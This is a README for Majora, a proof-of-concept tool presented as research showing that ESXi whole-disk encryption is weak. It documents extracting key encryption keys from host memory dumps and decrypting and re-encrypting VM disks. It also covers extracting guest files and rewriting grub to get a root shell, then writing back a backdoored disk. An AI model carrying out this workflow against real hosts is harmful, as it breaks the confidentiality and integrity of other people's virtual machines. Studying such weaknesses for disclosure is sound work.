# majora

## Overview

- To maximize resource usage and reduce costs, many turn to system or application virtualization. It can be particularly cost effective to delegate the hosting of such physical and virtual systems to a third party, such as a cloud service provider (CSP). With an infrastructure-as-a-service (IaaS) model, a CSP provides an entirely virtualized system, i.e., a "virtual machine" (VM). Although VMs are typically logically isolated from one another, they likely share at least some degree of hypervisor-managed resources. In an attempt to enhance the security of these hypervisor-managed VMs, some hypervisors, such as Broadcom's ESXi (formerly of VMware) offer whole-disk encryption solutions for a given VMs virtual disk file (e.g., a "-flat.vmdk" file). Of course, since the keys used for encrypting/decrypting data as it is written-to or read-from a given disk file must live within the hypervisor's memory, whole disk encryption provides little-to-no practical security benefits (since the host itself may be malign or otherwise compromised). Here, we provide Majora, a free, open-source python utility which demonstrates (via key extraction, virtual disk encryption, and virtual disk decryption) the fallacies of such a security measure.

As a disclaimer, no solution is perfect under all configurations; we have done our best to detail all preconditions necessary for using Majora, but mistakes do occur. Additionally, it must be noted, VMware has consistently worked hard to improve the security of their systems; Majora simply focuses on the implications associated with one of many available security solutions. We thank them for their continued efforts and seek to promote an atmosphere of exclusively cyber excellence and constructive criticism; negativity for the sake of negativity has no place here.

Enjoy!

## Software

There are three python scripts provided in the Majora repository: `majora.py`, `examples/extract_file.py`, and `examples/seize_bootloader.py`. Both example scripts are described further in the below [examples](#Examples) section.

Note: In our lab, we used an Ubuntu 24.04 virtual machine to run `majora.py` against relevant encrypted disks and associated files from an encrypted Ubuntu 24.04 guest running on an ESXI 8.0 host. This guest was encrypted using the default encryption mechanism provided by a compatible VCSA system, using `pykmip` as our key provider. We have also verified `majora.py` functions as expected on equivalent ESXI 6.7 and ESXI 7.0 hosts, though our search is not exhaustive across sub-minor (build) vesions.

### `majora.py`

Majora is written to be as user-friendly as possible, with only one source file (`majora.py`) being required (so it can be easily ported); still, it requires two packages to be installed, specifically:

```bash
pip install pycryptodome
pip install cryptography
```

The usage statement for `majora.py` provides some guidance on how to use the tool:

```bash
usage: majora.py [-h] (--decrypt | --encrypt | --dry_run) --vmdk_path VMDK_PATH --disk_path DISK_PATH --vmfd_path VMFD_PATH --kek KEK
                 [--physmem_dump_path PHYSMEM_DUMP_PATH] [--key_id_string KEY_ID_STRING] [--verbose] [--outfile OUTFILE]

Majora: Majora: ESXI + VCSA + Encrypted VMDK decryptor/encryptor/key-extractor

options:
  -h, --help            show this help message and exit
  --decrypt             When provided, Majora will attempt to decrypt the supplied disk file (mutually exclusive with `--encrypt` and `--dry_run`).
  --encrypt             When provided, Majora will attempt to encrypt the supplied disk file (mutually exclusive with `--decrypt` and `--dry_run`).
  --dry_run             When provided, Majora will attempt to extract and print relevant keys, but will perform neither encryption nor decryption of the supplied
                        disk file.

Required arguments:
  --vmdk_path VMDK_PATH
                        The path (absolute or relative) to the readable "*.vmdk" file (not the "*-flat.vmdk" file) for the respective encrypted (or decrypted)
                        disk.
  --disk_path DISK_PATH
                        The path (absolute or relative) to the readable "*-flat.vmdk" disk file. Based on whether `--encrypt` or `--decrypt` is provided, Majora
                        will either attempt to encrypt or decrypt this disk file.
  --vmfd_path VMFD_PATH
                        The path (absolute or relative) to the readable "*.vmfd" file for the respective encrypted (or decrypted) disk.
  --kek KEK             The key encryption key (as a hex string) to be used for data encryption key extraction and decryption, ultimately required for performing
                        the user-directed encryption (or decryption) operation on the user-supplied disk file. This argument is required unless `--key_id_string`
                        and `--physmem_dump_path` are both provided.

Optional arguments:
  --physmem_dump_path PHYSMEM_DUMP_PATH
                        The optional path (absolute or relative) to a readable file containing a physical memory dump of the HOST (i.e., the ESXI system itself).
                        By supplying this, if a user does not already have the respective encrypted virtual machine's key encryption key (KEK), Majora will
                        attempt to locate and extract it from the physical memory dump (note: this will, of course, increase the total runtime of Majora, scaling
                        linearly with the size of the physical memory dump. Also, note: when a physical memory dump is provided `--key_id_string` must also be
                        provided to specify the key ID to extract. If a user does not know the key ID string, loose guidance on obtaining this is provided at the
                        bottom of this file.
  --key_id_string KEY_ID_STRING
                        The key id string for the respective key encryption key a user wishes to have Majora attempt to locate and extract, prior to encryption
                        (or decryption) of the user-supplied disk file.
  --verbose, -v         Enable verbose message output
  --outfile OUTFILE, -o OUTFILE
                        An optional path for which the supplied disk will be either encrypted or decrypted into (depending on whether `--encrypt` or `--decrypt`
                        is supplied, respectively). If not provided, the result will be output to a file named `encrypted_<timestamp>.vmdk` or
                        `decrypted_<timestamp>.vmdk`, respectively. If provided, the path must lead to a writable location (if the file already exists, it will
                        be truncated and overwritten).

```

Without getting into too many of Broadcom / VMware's encryption implementation details, it perhaps suffices to say encryption and decryption require two primary keys: the key encryption key (KEK) and the data encryption key (DEK).

The KEK is used by the host system (i.e. the ESXI host to encrypt a second key (albeit through a bit of a roundabout process) known as the data encryption key (DEK). Notably, the KEK only ever exists in "host memory," and although one might be fooled into considering this secure; countless vulnerablities (considered outside the scope of this file) have demonstrated this is simply not the case. With VM-breakout (i.e., a guest breaking out of its isolated computing environment and gaining host access) capabilities, potentially malign hosts (i.e., an Infrastructure-as-a-Service (IaaS) provider either intentionally or unintentionally allows malign access to their host) and other threats, we hope to demonstrate the fallacy of this "secure" two-key model. Ultimately, we argue this two key model adds little security benefit but increases computing costs and latency.

The DEK exists within a given encrypted VM's "sidecar" (a .vmfd file); obtaining it requires multiple layers of decryption (itself relying on the KEK), parsing, and decoding; this is all handled for the user by `majora.py`

#### Assumptions

Note: The proof-of-concept vulnerability demonstrated by `majora.py` makes one primary assumption:

1. A user has access to the memory of the ESXI host (as would be the case for a CSP or host-compromising actor)

#### Obtaining the KEK

Given this assumption, `majora.py` provides its user a number of possible starting points for supplying the KEK, specifically, a user may:

1. Supply the KEK directly, or
2. Supply `majora.py` with the path to a memory dump of the target ESXI host, along with the key ID string (in which case `majora.py` will extract the KEK for the user)

As an example, assuming host system access, one can obtain the KEK via the below process:

1. Dump the memory of the ESXI host to a file, let's call it `snapshot.vmem` (for testing purposes, you can set up your lab to have your ESXI host itself virtualized, then simply take a live snapshot of your ESXI host, hence the filename used here)

2. Use your ESXI host's native `crypto-util` to obtain the key ID for your targeted encrypted virtual machine (VM). For example,

```
# Do not provide the `-flat.vmdk` file, this is the "small"
# text file we want to use here
crypto-util disk describe <path_to_vmdk_file.vmdk>
```

The above may yield something like:

   `vmware:key/fqid/<VMWARE-NULL>/pykmip/1`

Consider this string your "key ID"

Assuming the encrypted VM has been powered on at least once during the lifecycle of the ESXI host, it's respective key will exist in a corresponding physical memory dump. One can verify this using the `crypto-util` on the ESXI host. For example,

```
crypto-util keys iskeyincache 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1'`
```

The above may yield something like:

   `YES`

Indicating the key is indeed cached (in the ESXI host's memory)

3. Use Majora (see `--help`) to extract the KEK from memory by supplying `snapshot.vmem` and `vmware:key/fqid/<VMWARE-NULL>/pykmip/1` as appropriate arguments. For example,

    ```
    # Do not provide the `-flat.vmdk` file, this is the "small"
    # text file we want to use here
    python3 ./majora.py <...> --physmem_dump_path ./snapshot.vmem
    --key_id_string 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1'
    ```

    The above may yield something like the following 64 character (for the 32 byte key) output:    `"0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"`

    Consider this string your "KEK" (to be supplied to majora as
    the `--kek` argument).


#### Creating a "decrypted clone"

Note that a decrypted vmdk can be used to create a "decrypted clone" of the originally encrypted VMDK.

For example, to recreate the originally encrypted VM VM, one should
just select "use existing disk" when creating a new VM (ensuring the
vmdk ends with `-flat.vmdk`). It is also important to recreate the .vmdk
file (not the -flat.vmdk file) from the encrypted VM, but removing the
encrypted segments, i.e. the below file:

```bash
[root@localhost:/vmfs/volumes/690d7876-1a3c413c-252e-000c291eb286] cat ./encrypted-vm.vmdk
# Disk DescriptorFile
version=1
encoding="UTF-8"
CID=235a4312
parentCID=ffffffff
createType="vmfs"

# Extent description
RW 83886080 VMFS "encrypted-vm-flat.vmdk"

# The Disk Data Base
#DDB
ddb.adapterType = "lsilogic"
ddb.geometry.cylinders = "5221"
ddb.geometry.heads = "255"
ddb.geometry.sectors = "63"
ddb.longContentID = "f9cc8c655d3ff9717b2b29f3235a4312"
ddb.thinProvisiond = "1"
ddb.toolsInstallType = "4"
ddb.toolsVersion = "11360"
ddb.uuid = "60 00 C2 97 07 bc 50 27-8a e2 e0 49 8f 0b f6 15"
ddb.virtualHWVersion = "14"
```

#### Decrypting with `majora.py`

``` bash
python3 ./majora.py --decrypt --physmem_dump_path './snapshot.vmem' --key_id_string 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1' --vmdk_path './encrypted-vm.vmdk' --disk_path './encrypted-vm-flat.vmdk' --vmfd './encrypted-vm-0123456789abcdef.vmfd' --outfile './decrypted-vm-flat.vmdk'
```

#### Encrypting with `majora.py`

```bash
python3 ./majora.py --encrypt --physmem_dump_path './snapshot.vmem' --key_id_string 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1' --vmdk_path './encrypted-vm.vmdk' --disk_path './decrypted-vm-flat.vmdk' --vmfd './encrypted-vm-0123456789abcdef.vmfd' --outfile './encrypted-vm-flat.vmdk'
```

#### Extracting keys (`--dry_run`) with `majora.py`

```bash
python3 ./majora.py --dry_run --physmem_dump_path './snapshot.vmem' --key_id_string 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1' --vmdk_path './encrypted-vm.vmdk' --disk_path './decrypted-vm-flat.vmdk' --vmfd './encrypted-vm-0123456789abcdef.vmfd' --outfile './encrypted-vm-flat.vmdk'
```

There are, of course, many other powerful implications which result from the Majora-demonstrated vulnerabilities; an unsecure disk file is a majora security risk. Below, we provide only two trivial examples

## Examples

### `examples/extract_file.py`

This script is a simple python utility which provides ability to extract a file (specified by absolute path) from a decrypted disk, demonstrating the capability of `majora.py` to break the confidentiality of a given encrypted disk.

This script requires the below packages (on Ubuntu 24.04)

```bash
apt-get install sleuthkit
pip install pytsk3
```

Practically, one might use this example script like this:

``` bash
python3 ./majora.py --decrypt --physmem_dump_path './snapshot.vmem' --key_id_string 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1' --vmdk_path './encrypted-vm.vmdk' --disk_path './encrypted-vm-flat.vmdk' --vmfd './encrypted-vm-0123456789abcdef.vmfd' --outfile './decrypted-vm-flat.vmdk'
```

Where `snapshot.vmem` represents the physical memory of the relevant ESXI host, `vmware:key/fqid/<VMWARE-NULL>/pykmip/1` represents the key ID string of the relevant encrypted VM, `./encrypted-vm.vmdk` represents the VMDK of the relevant encrypted VM, `./encrypted-vm-flat.vmdk` represents the encrypted disk of the relevant encrypted VM, `encrypted-vm-012456789abcedf.vmfd` represents the sidecare of the relevant encrypted VM, and `./decrypted-vm-flat.vmdk` represents the location where the fully-decrypted disk file will be placed upon completion. Note: Since `majora.py` is decrypting an entire disk file, this operation can take some time to complete, depending on the size of `./encrypted-vm-flat.vmdk`.

Now, having decrypted the encrypted disk, one can use `examples/extract_file.py` to download a given file from the disk. For example:

```bash
python3 ./examples/extract_file.py --disk_path './decrypted-vm-flat.vmdk' --absolute_file_path '/etc/fstab'
```

Where `/etc/fstab` represents the path to the file a user might wish to download. One need only use their imagination here to select more useful or sensitive files, but we intentionally omit such recommendations since confidentiality is broken regardless.

### `examples/seize_bootloader.py`

This script is a simple python utility which provides the ability to "seize" an Ubuntu 24.04 default grub bootloader from a decrypted disk, demonstrating the capability of `majora.py` to break the integrity of a given encrypted disk.

Practically, one might use this example script like this:

``` bash
python3 ./majora.py --decrypt --physmem_dump_path './snapshot.vmem' --key_id_string 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1' --vmdk_path './encrypted-vm.vmdk' --disk_path './encrypted-vm-flat.vmdk' --vmfd './encrypted-vm-0123456789abcdef.vmfd' --outfile './decrypted-vm-flat.vmdk'
```

Where `snapshot.vmem` represents the physical memory of the relevant ESXI host, `vmware:key/fqid/<VMWARE-NULL>/pykmip/1` represents the key ID string of the relevant encrypted VM, `./encrypted-vm.vmdk` represents the VMDK of the relevant encrypted VM, `./encrypted-vm-flat.vmdk` represents the encrypted disk of the relevant encrypted VM, `encrypted-vm-012456789abcedf.vmfd` represents the sidecare of the relevant encrypted VM, and `./decrypted-vm-flat.vmdk` represents the location where the fully-decrypted disk file will be placed upon completion. Note: Since `majora.py` is decrypting an entire disk file, this operation can take some time to complete, depending on the size of `./encrypted-vm-flat.vmdk`.

Now, having decrypted the encrypted disk, one can use `examples/seize_bootloader.py` to overwrite the bootloader strings in `/etc/grub/grub.cfg` and force a boot into /bin/bash as the root user, with the filesystem mounted as `rw` (instead of the default `ro`)

```bash
python3 ./examples/seize_bootloader.py --disk_path ./decrypted-vm-flat.vmdk
```

At this point, one could simple create a cloned virtual machine, boot the decrypted system into the seized bootloader, modify the root password, upload malware, install a backdoor, etc. Upon completion, one could "recrypt" the disk and overwrite the original encrypted disk with the modified disk using the below command.

```bash
python3 ./majora.py --encrypt --physmem_dump_path './snapshot.vmem' --key_id_string 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1' --vmdk_path './encrypted-vm.vmdk' --disk_path './decrypted-vm-flat.vmdk' --vmfd './encrypted-vm-0123456789abcdef.vmfd' --outfile './encrypted-vm-flat-malign.vmdk'

# Overwrite the "true" encrypted disk file with the malign copy we have made
cp ./encrypted-vm-flat-malign.vmdk ./encrypted-vm-flat.vmdk
```
